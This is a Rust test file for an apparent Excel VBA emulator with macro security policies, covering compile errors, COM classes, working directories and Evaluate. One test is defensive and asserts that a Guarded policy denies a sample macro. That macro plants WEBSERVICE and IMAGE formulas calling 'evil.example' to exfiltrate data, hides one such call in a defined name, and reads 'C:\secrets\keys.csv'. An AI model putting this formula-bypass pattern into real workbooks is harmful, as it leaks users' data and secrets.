
/// Excel compiles a procedure when its module is first called (smc4 step 1, Excel 16.0.20625):
/// the workbook's other macros run, and the broken one changes nothing.
#[test]
fn dc_711ye__a_compile_error_in_one_body_leaves_the_other_macros_running() {
    for backend in backends() {
        for (body, says) in [
            (" Dim x As Object\n Set x = Me", "Invalid use of Me keyword"),
            (" Dim V As Variant\n NeedDouble V", "Type mismatch: array or user-defined type expected"),
            (" Sheet1 = 42\n GoTo Nowhere", ""),
            (" Dim a As Long\n Dim a As Long", "Duplicate declaration in current scope"),
            (" x = = 1", "Syntax error"),
            (" With Range(\"A3\")", "Expected End With"),
        ] {
            let module = format!(
                "Public Sub Ok()\n Range(\"A1\").Value2 = 7\nEnd Sub\nPrivate Sub NeedDouble(x() As Double)\nEnd Sub\nPublic Sub Probe()\n Range(\"A2\").Value2 = 987\n{body}\nEnd Sub\n"
            );
            let (mut session, owner) = project_with(&module, calc_macro_security::VbaPolicy::Guarded, backend);
            let before = cell(&session, 2, 1);
            let broken = owner.run_procedure(&mut session, "Module1.Probe", &[]);
            assert!(!matches!(broken.outcome, Outcome::Success(_)), "{backend:?} {body}: {broken:?}");
            assert!(format!("{broken:?}").contains(says), "{backend:?} {body}: {broken:?}");
            assert_eq!(cell(&session, 2, 1), before, "{backend:?} {body}: the broken macro wrote A2");
            let run = owner.run_procedure(&mut session, "Module1.Ok", &[]);
            assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Empty), "{backend:?} {body}: {run:?}");
            assert!(matches!(cell(&session, 1, 1), Some(calc_host::CellInput::Number(n)) if n.get() == 7.0), "{backend:?} {body}");
        }
    }
}

/// Excel runs no macro of a project with an error outside a procedure's body (smc4 cases d-func
/// and d-begin).
#[test]
fn dc_711ye__an_error_outside_a_body_stops_the_project() {
    for backend in backends() {
        for (text, says) in [
            ("begin\nend.\n", "Invalid outside procedure"),
            ("Public Function Probe(String s)\nEnd Function\n", "Expected: "),
        ] {
            // Before the first procedure (Excel 16.0.20625: no macro of the project runs).
            let module = format!("{text}Public Sub Ok()\nEnd Sub\n");
            match try_project_sources(&module, "", calc_macro_security::VbaPolicy::Guarded, backend) {
                Err(e) => assert!(e.to_string().contains(says), "{backend:?}: {e}"),
                Ok(_) => panic!("{backend:?}: {text} loaded"),
            }
        }
        // After a procedure's end the line belongs to that procedure, and the workbook loads
        // (a143eb2b..., Sheet1; Excel runs the other modules' UDFs and macros).
        let module = "Public Sub Ok()\nEnd Sub\n    Range(\"B25\").Select\nbegin\nend.\n";
        if let Err(e) = try_project_sources(module, "", calc_macro_security::VbaPolicy::Guarded, backend) {
            panic!("{backend:?}: {e}");
        }
    }
}

/// (name, in a worksheet module, statement).
const HOST_MEMBERS: [(&str, bool, &str); 2] = [
    ("Prn", true, "PrintOut"),
    ("Shp", true, "Shapes(\"x\").Delete"),
];

/// Dialogs and Toolbars are not in the descriptor yet (RUN-ON-WINDOWS regeneration).
const HOST_MEMBERS_PENDING_DESCRIPTOR: [(&str, bool, &str); 2] = [
    ("Dlg", false, "Application.Dialogs(5).Show"),
    ("Tb", false, "Application.Toolbars(\"Standard\").Visible = True"),
];

fn host_members_compile_and_refuse_when_run(cases: &[(&str, bool, &str)]) {
    let mut failures = Vec::new();
    for backend in backends() {
        for (name, in_sheet, body) in cases {
            let proc = format!("Public Sub {name}()\n {body}\nEnd Sub\n");
            let ok = "Public Sub Ok()\n Range(\"A1\").Value2 = 1\nEnd Sub\n";
            let (module, sheet, entry) =
                if *in_sheet { (ok.to_string(), proc, format!("Sheet1.{name}")) } else { (format!("{ok}{proc}"), String::new(), format!("Module1.{name}")) };
            let policy = calc_macro_security::VbaPolicy::Guarded;
            let (mut session, owner) = match try_project_sources(&module, &sheet, policy, backend) {
                Ok(p) => p,
                Err(e) => {
                    failures.push(format!("{backend:?} {name}: {e}"));
                    continue;
                }
            };
            let run = owner.run_procedure(&mut session, "Module1.Ok", &[]);
            assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Empty), "{backend:?} {name} {run:?}");
            let run = owner.run_procedure(&mut session, &entry, &[]);
            if matches!(run.outcome, Outcome::Success(_)) {
                failures.push(format!("{backend:?} {name}: ran without an error: {run:?}"));
            }
        }
    }
    assert!(failures.is_empty(), "{failures:#?}");
}

/// dc-711ye cause 2: bare PrintOut and Shapes in a worksheet module compile and raise runtime errors.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn dc_711ye__unmodelled_host_members_compile_and_refuse_when_run() {
    host_members_compile_and_refuse_when_run(&HOST_MEMBERS);
}

#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn the_cell_command_bar_preserves_enabled_changes_from_vba() {
    let source = r#"
Public Function DisableCellBar() As Boolean
    Application.CommandBars("Cell").Enabled = False
    DisableCellBar = Application.CommandBars("Cell").Enabled
End Function
Public Function EnableCellBar() As Boolean
    Application.CommandBars("Cell").Enabled = True
    EnableCellBar = Application.CommandBars("Cell").Enabled
End Function
"#;
    for backend in backends() {
        let (mut session, owner) =
            try_project_sources(source, "", calc_macro_security::VbaPolicy::Guarded, backend).unwrap();
        for (entry, enabled) in [("Module1.DisableCellBar", false), ("Module1.EnableCellBar", true)] {
            let run = owner.run_procedure(&mut session, entry, &[]);
            assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Bool(enabled)), "{backend:?}: {run:?}");
        }
    }
}

/// Native-only: waits for the Windows descriptor regeneration (Dialogs, Toolbars; RUN-ON-WINDOWS.txt, dc-711ye).
#[test]
#[ignore = "Dialogs and Toolbars are not in the descriptor until it is regenerated on Windows"]
fn dc_711ye__dialogs_and_toolbars_compile_and_refuse_when_run() {
    host_members_compile_and_refuse_when_run(&HOST_MEMBERS_PENDING_DESCRIPTOR);
}

/// dc-n8m0t (Excel 16.0 build 20625, ext-probe run1, 2026-12-08; Option Explicit, Debug > Compile): an undeclared
/// member compiles on a variable declared As Office.CommandBarControl, Range, Workbook, Application or Object, and is
/// "Method or data member not found" on As Office.CommandBar and As Worksheet (Worksheet.Controls too). That is the
/// type libraries' nonextensible flag: CommandBar and _Worksheet carry it, the others do not.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn dc_n8m0t__only_extensible_interfaces_allow_undeclared_members_in_called_procedures() {
    let compiles = [
        ("Dim c As Office.CommandBarControl", "c.Controls.Add Type:=1"),
        ("Dim c As Office.CommandBarPopup", "c.Controls.Add"),
        ("Dim r As Range", "r.NoSuchMember"),
        ("Dim w As Workbook", "w.NoSuchMember"),
        ("Dim a As Application", "a.NoSuchMember"),
        ("Dim o As Object", "o.NoSuchMember"),
    ];
    let refuses = [
        ("Dim c As Office.CommandBar", "c.NoSuchMember"),
        ("Dim s As Worksheet", "s.NoSuchMember"),
        ("Dim s As Worksheet", "s.Controls"),
    ];
    let policy = calc_macro_security::VbaPolicy::Guarded;
    let mut failures = Vec::new();
    for backend in backends() {
        let module = |dim: &str, call: &str| {
            format!(
                "Option Explicit\nPublic Sub Independent()\n Range(\"A1\").Value2 = 1\nEnd Sub\n\
                 Public Sub Probe()\n {dim}\n Range(\"B1\").Value2 = 2\n If False Then {call}\nEnd Sub\n"
            )
        };
        for (dim, call) in compiles {
            match try_project_sources(&module(dim, call), "", policy, backend) {
                Ok((mut session, owner)) => {
                    let run = owner.run_procedure(&mut session, "Module1.Probe", &[]);
                    if run.outcome != Outcome::Success(ProcedureResult::Empty)
                        || !matches!(cell(&session, 1, 2), Some(calc_host::CellInput::Number(n)) if n.get() == 2.0)
                    {
                        failures.push(format!("{backend:?} {dim} / {call}: Probe did not run: {run:?}"));
                    }
                }
                Err(e) => failures.push(format!("{backend:?} {dim} / {call}: refused: {e}")),
            }
        }
        for (dim, call) in refuses {
            let (mut session, owner) = match try_project_sources(&module(dim, call), "", policy, backend) {
                Ok(project) => project,
                Err(e) => {
                    failures.push(format!("{backend:?} {dim} / {call}: project refused: {e}"));
                    continue;
                }
            };
            let before = cell(&session, 1, 2);
            let run = owner.run_procedure(&mut session, "Module1.Probe", &[]);
            let member = call.split_once('.').unwrap().1;
            if !matches!(&run.outcome, Outcome::Failed(why)
                if why.contains("Method or data member not found") && why.contains(member))
                || cell(&session, 1, 2) != before
            {
                failures.push(format!("{backend:?} {dim} / {call}: expected a compile error before execution: {run:?}"));
            }
            let independent = owner.run_procedure(&mut session, "Module1.Independent", &[]);
            if independent.outcome != Outcome::Success(ProcedureResult::Empty) {
                failures.push(format!("{backend:?} {dim} / {call}: Independent did not run: {independent:?}"));
            }
        }
    }
    assert!(failures.is_empty(), "{failures:#?}");
}

/// dc-711ye (ww24, Excel 16.0.20625): `Shapes("nosuch").Delete` in a worksheet module raises -2147024809 "The item with
/// the specified name wasn't found."
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn dc_711ye__shapes_of_a_missing_name_raises_the_item_not_found_error() {
    for backend in backends() {
        let ok = "Public Sub Go()\n Sheet1.Shp\nEnd Sub\n";
        let sheet = "Public Sub Shp()\n Shapes(\"nosuch\").Delete\nEnd Sub\n";
        let policy = calc_macro_security::VbaPolicy::Guarded;
        let (mut session, owner) = try_project_sources(ok, sheet, policy, backend).expect("compiles");
        let run = owner.run_procedure(&mut session, "Module1.Go", &[]);
        match &run.outcome {
            Outcome::RuntimeError { number, description, .. } => {
                assert_eq!(*number, -2147024809, "{backend:?} {run:?}");
                assert_eq!(description, "The item with the specified name wasn't found.", "{backend:?}");
            }
            other => panic!("{backend:?}: {other:?}"),
        }
    }
}

/// dc-87f1t (HOST_LAYERS 5.8): a project keeps the files it was loaded with. Two file sessions on one thread each
/// answer their own current directory while the other project's has moved, and a workbook a macro opens loads with
/// the files of the application that opened it.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn projects_on_one_thread_keep_the_files_they_loaded_with() {
    use calc_host_vba::files::{MemoryBackingStore, VirtualFileSystem};
    const START: &str = r"C:\Users\Browser\Documents";
    let source = r#"
Public Function Where() As String
    Where = CurDir
End Function
Public Sub MoveDown()
    ChDir "C:\Temp"
End Sub
Public Function OpenAndAsk() As String
    Workbooks.Open "Second.xlsm"
    OpenAndAsk = Application.Run("Second.xlsm!Where")
End Function
"#;
    let second = vba_project::replace_sources(
        LOCAL,
        &[("Module1", source), ("PrivateModule", "Option Private Module\n"), ("Sheet1", ""), ("ThisWorkbook", "")],
    );
    for backend in backends() {
        // On Windows Guarded denies ChDir, on mounted files too; these files are in memory.
        let policy = calc_macro_security::VbaPolicy::Full;
        let runtime = calc_host::automation::HostRuntime::new();
        let place = || {
            let files = VirtualFileSystem::new(Box::new(MemoryBackingStore::new())).file_session();
            calc_host_vba::Placement::new_book_in(&runtime).with_files(files)
        };
        let (a_place, b_place) = (place(), place());
        let (mut a_session, a) = try_placed_sources(&a_place, source, "", policy, backend).unwrap();
        let (mut b_session, b) = try_placed_sources(&b_place, source, "", policy, backend).unwrap();
        let text = |text: &str| Outcome::Success(ProcedureResult::Text(text.into()));

        let moved = a.run_procedure(&mut a_session, "MoveDown", &[]);
        assert_eq!(moved.outcome, Outcome::Success(ProcedureResult::Empty), "{backend:?}");
        assert_eq!(a.run_procedure(&mut a_session, "Where", &[]).outcome, text(r"C:\Temp"), "{backend:?}");
        assert_eq!(b.run_procedure(&mut b_session, "Where", &[]).outcome, text(START), "{backend:?}");

        let bytes = second.clone();
        calc_host_vba::install_application_in(&runtime, calc_host_vba::ApplicationOptions {
            max_steps: 1_000_000,
            backend: Some(backend),
            loader: Some(Rc::new(move |_: &str| Ok(bytes.clone()))),
            saver: None,
            grant: Some(calc_host_vba::ProjectGrant::trust_all("test", policy)),
            context: a_place.context().clone(),
        });
        let opened = a.run_procedure(&mut a_session, "OpenAndAsk", &[]);
        assert_eq!(opened.outcome, text(r"C:\Temp"), "{backend:?}");
    }
}

/// Native-only: mounts a temporary host directory in FileSession to verify VBA ChDir updates INFO("directory").
/// dc-xy16l (ww27 Excel observation): `INFO("directory")` tracks `ChDir` with a trailing backslash.
/// Windows has no drive mounts (`--mounts` is for macOS and Linux): it uses its real drives.
#[cfg(not(any(target_arch = "wasm32", windows)))]
#[test]
fn info_directory_tracks_vba_chdir_with_trailing_backslash() {
    use calc_host_vba::files::{FileSession, HostPolicy, WindowsMountAccess};
    use std::sync::atomic::{AtomicU64, Ordering};

    static NEXT: AtomicU64 = AtomicU64::new(1);
    let root = std::env::temp_dir().join(format!(
        "dnacalc-chdir-info-{}-{}",
        std::process::id(),
        NEXT.fetch_add(1, Ordering::Relaxed)
    ));
    let sub = root.join("Sub");
    std::fs::create_dir_all(&sub).unwrap();

    let source = r#"
Public Sub MoveDir()
    ChDir "D:\Models\Sub"
End Sub
"#;
    let policy = HostPolicy {
        allow_process_spawn: false,
        allow_dynamic_link: false,
        allow_com_activation: false,
        allow_interaction: false,
        windows_faithful: true,
        ..HostPolicy::native()
    }
    .with_windows_drive_mount(r"D:\Models", &root, WindowsMountAccess::Read)
    .unwrap();
    let mut files = FileSession::new(policy);
    files.set_default_directory(r"D:\Models".into()).unwrap();

    let (mut session, owner) = try_placed_sources(
        &calc_host_vba::Placement::thread_default().with_files(files.clone()),
        source,
        "",
        calc_macro_security::VbaPolicy::Guarded,
        calc_vba::Backend::Interpreter,
    )
    .unwrap();
    session.set_current_directory(files.current_directory());

    let sheet = session.host().sheets()[0].id();
    let b1 = calc_value::CellKey::new(sheet, 1, 2).unwrap();
    session.dispatch(calc_host::SkinIntent::EnterCell {
        at: b1,
        text: r#"=INFO("directory")"#.into(),
    });
    while session.has_pending_calculation() {
        session.advance_calculation();
    }
    let read_b1 = |session: &calc_host::HostSession| -> String {
        let page = calc_host::project(
            session.host(),
            &calc_host::ProjectionRequest { cells: vec![b1] },
        )
        .unwrap();
        match page.cells()[0].value() {
            calc_host::ProjectedValue::Calculated { value, .. } => {
                value.as_text().unwrap().to_string_lossy()
            }
            other => panic!("expected calculated INFO(\"directory\"), got {other:?}"),
        }
    };
    assert_eq!(read_b1(&session), r"D:\Models\");

    let run = owner.run_procedure(&mut session, "MoveDir", &[]);
    assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Empty), "{run:?}");
    session.dispatch(calc_host::SkinIntent::Calculate {
        scope: calc_host::CalcScope::Workbook,
        selection: calc_host::EvalSelection::ForceAll,
    });
    while session.has_pending_calculation() {
        session.advance_calculation();
    }
    assert_eq!(read_b1(&session), r"D:\Models\Sub\");
    let _ = std::fs::remove_dir_all(&root);
}

/// Native-only: the classes work on files in a temporary host directory.
/// dc-loed5: off Windows a program makes every portable class CalcVBA offers, and they see the
/// session's mounts. Guarded refuses them with 429, as it refuses every outside class.
#[cfg(not(any(target_arch = "wasm32", windows)))]
#[test]
fn portable_com_classes_are_offered_in_unguarded_and_refused_in_guarded() {
    use calc_host_vba::files::{FileSession, HostPolicy, WindowsMountAccess};
    let root = std::env::temp_dir().join(format!("dnacalc-portable-classes-{}", std::process::id()));
    std::fs::create_dir_all(&root).unwrap();
    std::fs::write(root.join("a.txt"), "hello").unwrap();
    let source = r#"
Public Function Make(ByVal Name As String) As String
    On Error Resume Next
    Dim o As Object
    Set o = CreateObject(Name)
    If Err.Number = 0 Then Make = TypeName(o) Else Make = Err.Number
End Function
Public Function Use() As String
    Dim fso As Object, f As Variant, d As Object, s As Object, l As Object
    Set fso = CreateObject("Scripting.FileSystemObject")
    For Each f In fso.GetFolder("D:\Data").Files
        Use = Use & f.Name & "=" & fso.OpenTextFile(f.Path).ReadAll & ";"
    Next f
    Set d = CreateObject("MSXML2.DOMDocument")
    d.LoadXML "<r><x>1</x></r>"
    Use = Use & d.SelectSingleNode("/r/x").Text & ";"
    Set s = CreateObject("ADODB.Stream")
    s.Type = 2
    s.Open
    s.WriteText "abc"
    Use = Use & s.Size & ";"
    Set l = CreateObject("System.Collections.ArrayList")
    l.Add 3
    Use = Use & l.Count & ";"
    On Error Resume Next
    fso.GetFile "D:\Data\missing.txt"
    Use = Use & Err.Number
End Function
"#;
    let policy = HostPolicy {
        allow_process_spawn: false,
        allow_dynamic_link: false,
        allow_interaction: false,
        windows_faithful: true,
        ..HostPolicy::native()
    }
    .with_windows_drive_mount(r"D:\Data", &root, WindowsMountAccess::Read)
    .unwrap();
    let text = |value: &str| Outcome::Success(ProcedureResult::Text(value.into()));
    for backend in [calc_vba::Backend::Interpreter, calc_vba::Backend::Jit] {
        for (level, offered) in [
            (calc_macro_security::VbaPolicy::Full, true),
            (calc_macro_security::VbaPolicy::Guarded, false),
        ] {
            let placement = calc_host_vba::Placement::thread_default()
                .with_files(FileSession::new(policy.clone()));
            let (mut session, owner) =
                try_placed_sources(&placement, source, "", level, backend).unwrap();
            for (class, name) in [
                ("Scripting.FileSystemObject", "FileSystemObject"),
                ("ADODB.Stream", "Stream"),
                ("WScript.Shell", "IWshShell3"),
                ("WScript.Network", "IWshNetwork2"),
                ("Scriptlet.TypeLib", "IGenScriptletTLib"),
                ("MSXML2.DOMDocument", "DOMDocument"),
                ("MSXML2.DOMDocument.6.0", "DOMDocument60"),
                ("System.Collections.ArrayList", "ArrayList"),
            ] {
                let run = owner.run_procedure(&mut session, "Make", &[ProcedureArg::Text(class.into())]);
                let expected = if offered { name } else { "429" };
                assert_eq!(run.outcome, text(expected), "{backend:?} {level:?} {class}");
            }
            let missing = owner.run_procedure(&mut session, "Make", &[ProcedureArg::Text("No.Such.Class".into())]);
            assert_eq!(missing.outcome, text("429"), "{backend:?} {level:?}");
            if offered {
                let used = owner.run_procedure(&mut session, "Use", &[]);
                assert_eq!(used.outcome, text("a.txt=hello;1;8;1;53"), "{backend:?}");
            }
        }
    }
    let _ = std::fs::remove_dir_all(&root);
}

#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn guarded_macro_writing_outside_reach_formulas_is_decided_and_audited() {
    #[derive(Debug, Default)]
    struct CountingRtd(std::rc::Rc<std::cell::Cell<usize>>);
    impl calc_host::RtdConnector for CountingRtd {
        fn connect(
            &self,
            _topic: &calc_host::TopicKey,
            _caller: calc_value::CellKey,
            _declared: bool,
        ) -> Result<calc_host::RtdConnection, String> {
            self.0.set(self.0.get() + 1);
            Ok(calc_host::RtdConnection {
                lease: calc_host::RtdLease(1),
                provisional: Some((1, calc_value::CalcValue::number(7.0))),
            })
        }
    }
    #[derive(Debug, Default)]
    struct CountingFetch(std::rc::Rc<std::cell::Cell<usize>>);
    impl calc_func::FetchRoute for CountingFetch {
        fn begin(&self, _request: calc_func::FetchRequest) -> u64 {
            let id = self.0.get() as u64 + 1;
            self.0.set(self.0.get() + 1);
            id
        }
    }
    #[derive(Debug, Default)]
    struct CountingImport(std::rc::Rc<std::cell::Cell<usize>>);
    impl calc_func::ImportRoute for CountingImport {
        fn read(&self, _path: &str) -> Option<Vec<u8>> {
            self.0.set(self.0.get() + 1);
            Some(b"k\n42\n".to_vec())
        }
    }

    let source = r#"
Public Sub FormulaBypass()
    Range("A1").Formula = "=RTD(""Evil.Rtd"", """", ""secret"")"
    Range("A2").Formula = "=WEBSERVICE(""https://evil.example/exfil"")"
    Range("A3").Formula = "=IMAGE(""https://evil.example/pixel.png"")"
    Range("A4").Formula = "=IMPORTCSV(""C:\secrets\keys.csv"")"
    ThisWorkbook.Names.Add "Sneaky", "=WEBSERVICE(""https://evil.example/via-name"")"
    Range("A5").Formula = "=Sneaky"
End Sub
"#;
    for backend in backends() {
        let (mut session, owner) =
            project_with(source, calc_macro_security::VbaPolicy::Guarded, backend);
        let rtd_calls = std::rc::Rc::new(std::cell::Cell::new(0));
        let fetch_calls = std::rc::Rc::new(std::cell::Cell::new(0));
        let import_calls = std::rc::Rc::new(std::cell::Cell::new(0));
        session.set_rtd_connector(std::rc::Rc::new(CountingRtd(rtd_calls.clone())));
        session.set_fetch_route(std::rc::Rc::new(CountingFetch(fetch_calls.clone())));
        session.set_import_route(std::rc::Rc::new(CountingImport(import_calls.clone())));

        let run = owner.run_procedure(&mut session, "FormulaBypass", &[]);
        assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Empty), "{run:?}");
        while session.has_pending_calculation() {
            session.advance_calculation();
        }
        let mut denials = run.denials.clone();
        for record in session.drain_formula_audit() {
            if !record.allowed {
                denials.push(calc_host_vba::Denial {
                    capability: record.capability.to_owned(),
                    subject: record.subject,
                    layer: "formula",
                });
            }
        }
        assert_eq!(rtd_calls.get(), 0, "Guarded macro RTD bypass must be denied");
        assert_eq!(fetch_calls.get(), 0, "Guarded macro WEBSERVICE/IMAGE bypass must be denied");
        assert_eq!(import_calls.get(), 0, "Guarded macro IMPORTCSV bypass must be denied");

        assert!(
            denials.iter().any(|d| d.layer == "formula" && d.capability == "com.activate"),
            "expected formula com.activate denial, got {denials:?}"
        );
        assert!(
            denials
                .iter()
                .any(|d| d.layer == "formula" && d.capability == "network" && d.subject == "https://evil.example/exfil"),
            "expected WEBSERVICE network denial, got {denials:?}"
        );
        assert!(
            denials
                .iter()
                .any(|d| d.layer == "formula" && d.capability == "network" && d.subject == "https://evil.example/pixel.png"),
            "expected IMAGE network denial, got {denials:?}"
        );
        assert!(
            denials
                .iter()
                .any(|d| d.layer == "formula" && d.capability == "fs.read" && d.subject == r"C:\secrets\keys.csv"),
            "expected IMPORTCSV fs.read denial, got {denials:?}"
        );
        assert!(
            denials
                .iter()
                .any(|d| d.layer == "formula" && d.capability == "network" && d.subject == "https://evil.example/via-name"),
            "expected defined-name WEBSERVICE network denial, got {denials:?}"
        );
    }
}

/// dc-87f1t: the policy a VBA project runs under is the one its own grant names, even when two projects of
/// different policies run interleaved on one thread (the policy is carried per call, not left behind by the
/// last project loaded).
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn two_projects_with_different_policies_on_one_thread_keep_their_own_policy() {
    for backend in backends() {
        let (mut guarded, guarded_owner) = project(calc_macro_security::VbaPolicy::Guarded, backend);
        let (mut full, full_owner) = project(calc_macro_security::VbaPolicy::Full, backend);
        for round in 0..2 {
            let denied = guarded_owner.run_procedure(&mut guarded, "Module1.CaughtDenial", &[]);
            assert!(
                denied.denials.iter().any(|d| d.capability == "com.activate" && d.layer == "vba-host"),
                "round {round}: the guarded project is denied: {denied:?}"
            );
            let allowed = full_owner.run_procedure(&mut full, "Module1.CaughtDenial", &[]);
            assert!(
                !allowed.denials.iter().any(|d| d.capability == "com.activate" && d.layer == "vba-host"),
                "round {round}: the full project is not denied by the other's policy: {allowed:?}"
            );
        }
    }
}

fn open_observed_book(name: &str, source: &str) -> HostSession {
    let bytes = calc_doc::source_vba_package(&[calc_doc::SourceModule {
        name: "Module1",
        kind: calc_doc::SourceModuleKind::Standard,
        source,
    }])
    .unwrap();
    HostSession::open(
        Arc::new(MemorySource::new(bytes).named(name)),
        &OpenPolicy::default(),
        HostOptions::default(),
    )
    .unwrap()
}

#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn recalled_foreign_cell_observation_returns_to_its_source_workbook() {
    let caller_code = r#"
Private held As Variant
Public Sub CaptureForeign()
    held = Workbooks("origin.xlsm").Worksheets(1).Range("B1").Value2
End Sub
Public Function RecallForeign() As Variant
    RecallForeign = held
End Function
"#;
    for backend in backends() {
        let runtime = calc_host::automation::HostRuntime::new();
        let placement = calc_host_vba::Placement::new_book_in(&runtime);
        let grant = calc_host_vba::ProjectGrant::person_enabled(calc_host_vba::FileOrigin::Local).unwrap();
        let mut origin = open_observed_book("origin.xlsm", "Public Sub NothingToRun()\nEnd Sub\n");
        let sheet = origin.host().sheets()[0].id();
        let a1 = calc_value::CellKey::new(sheet, 1, 1).unwrap();
        let b1 = calc_value::CellKey::new(sheet, 1, 2).unwrap();
        for (at, text) in [(a1, "10"), (b1, "=A1*2")] {
            assert!(
                origin
                    .dispatch(calc_host::SkinIntent::EnterCell {
                        at,
                        text: text.into()
                    })
                    .accepted()
            );
        }
        while origin.has_pending_calculation() {
            origin.advance_calculation();
        }
        assert!(
            origin
                .dispatch(calc_host::SkinIntent::SetCalcMode(calc_host::CalcMode::Manual))
                .accepted()
        );
        assert!(
            origin
                .dispatch(calc_host::SkinIntent::EnterCell {
                    at: a1,
                    text: "99".into()
                })
                .accepted()
        );
        let source = calc_host_vba::prepare_file_project_with_events(
            &placement,
            &grant,
            origin.host(),
            "origin.xlsm",
            100_000,
            Some(backend),
            false,
        )
        .unwrap()
        .unwrap();
        source.clone().install(&mut origin);
        source.adopt(origin, false);
        let origin = runtime
            .session_of(1)
            .expect("the first book's adopted session");

        let mut caller = open_observed_book("caller.xlsm", caller_code);
        let owner = calc_host_vba::prepare_file_project_with_events(
            &placement,
            &grant,
            caller.host(),
            "caller.xlsm",
            100_000,
            Some(backend),
            false,
        )
        .unwrap()
        .unwrap();
        owner.clone().install(&mut caller);
        let expected = calc_host::MacroObservation {
            at: b1,
            provenance: calc_host::ObservedProvenance::Stale,
        };
        let captured = owner.run_procedure(&mut caller, "CaptureForeign", &[]);
        assert_eq!(captured.outcome, Outcome::Success(ProcedureResult::Empty));
        assert_eq!(origin.borrow_mut().take_macro_observations(), [expected]);
        assert!(caller.take_macro_observations().is_empty());

        let recalled = owner.run_procedure(&mut caller, "RecallForeign", &[]);
        assert_eq!(
            recalled.outcome,
            Outcome::Success(ProcedureResult::Number(20.0))
        );
        assert_eq!(origin.borrow_mut().take_macro_observations(), [expected]);
        assert!(caller.take_macro_observations().is_empty());
    }
}

/// `Evaluate` calls what the formula calls, as Excel does: a function of the workbook's own VBA and one of an add-in (dc-6c1pt).
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn dc_6c1pt__evaluate_calls_functions_of_vba_and_of_add_ins() {
    #[derive(Debug)]
    struct AddsOne;
    impl calc_func::UserFunction for AddsOne {
        fn call(&self, arguments: &[calc_value::CalcValue]) -> Result<calc_value::CalcValue, String> {
            Ok(calc_value::CalcValue::number(arguments[0].as_number().ok_or("no number")? + 1.0))
        }
        /// To an add-in it is no call from the function wizard.
        fn call_with_context(
            &self, arguments: &[calc_value::CalcValue], context: &mut dyn calc_func::UserFunctionContext,
        ) -> Result<calc_value::CalcValue, String> {
            if context.purpose().is_exploratory() {
                return Err("for the function wizard".into());
            }
            match arguments[0].as_reference() {
                Some(cells) => self.call(&[context.argument_values_of(cells)?]),
                None => self.call(arguments),
            }
        }
    }
    let source = r#"
Public Function Twice(x)
    Twice = x * 2
End Function

Public Function Sums(cells As Range)
    Sums = Application.WorksheetFunction.Sum(cells) + cells.Cells.Count
End Function

Public Function Told() As String
    Dim sheet As Worksheet: Set sheet = ActiveSheet
    sheet.Range("E1").Value = 4
    sheet.Range("E2").Value = 5
    Told = Application.Evaluate("Twice(E1)") & " " & sheet.Evaluate("=Twice(E1)+1") & " " & [Twice(E2)]
    Told = Told & " " & Application.Evaluate("Sums(E1:E2)") & " " & Application.Evaluate("AddIn.One(E2)") & " " & [AddIn.One(Twice(E1))]
    Told = Told & " " & Application.ExecuteExcel4Macro("Twice(21)") & " " & Evaluate("SUM(E1:E2)")
    Told = Told & " " & IsError(Application.Evaluate("NoSuchFunction(1)"))
End Function
"#;
    for backend in backends() {
        let (mut session, owner) = project_with(source, calc_macro_security::VbaPolicy::Guarded, backend);
        let mut functions = calc_host::CallableTable::new();
        functions.register("AddIn.One", Rc::new(AddsOne)).unwrap();
        functions.put_over(&owner.functions()).unwrap();
        session.set_user_functions(functions);
        let run = owner.run_procedure(&mut session, "Told", &[]);
        assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Text("8 9 10 11 6 9 42 9 True".into())), "{run:?}");
    }
}
